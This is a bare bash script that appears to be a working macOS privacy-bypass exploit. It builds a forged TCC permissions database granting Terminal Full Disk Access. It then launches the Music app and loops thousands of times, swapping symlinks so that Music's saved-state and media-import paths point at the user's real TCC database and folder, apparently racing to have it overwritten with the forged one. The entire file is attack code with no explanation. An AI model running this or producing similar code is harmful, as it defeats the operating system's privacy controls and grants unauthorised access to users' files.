#!/bin/bash
HOME_DIR="$HOME"
TCC_DIR="$HOME_DIR/Library/Application Support/com.apple.TCC"
TCC_DB="$TCC_DIR/TCC.db"
SAVED_STATE="$HOME_DIR/Library/Saved Application State/com.apple.Music.savedState"
MEDIA_DIR="$HOME_DIR/Music/Music/Media.localized/Import"
FORGED_DB="/tmp/TCC.db"

sqlite3 "$FORGED_DB" "INSERT OR REPLACE INTO access (service, client, client_type, auth_value, auth_reason, auth_version) VALUES ('kTCCServiceSystemPolicyAllFiles', 'com.apple.Terminal', 0, 2, 4, 1);"

open -a Music

i=0
while [ "$i" -lt 10000 ]; do
    rm -f "$SAVED_STATE"
    ln -s "$TCC_DB" "$SAVED_STATE"
    rm -f "$MEDIA_DIR"
    ln -s "$TCC_DIR" "$MEDIA_DIR"
    i=$((i + 1))
done
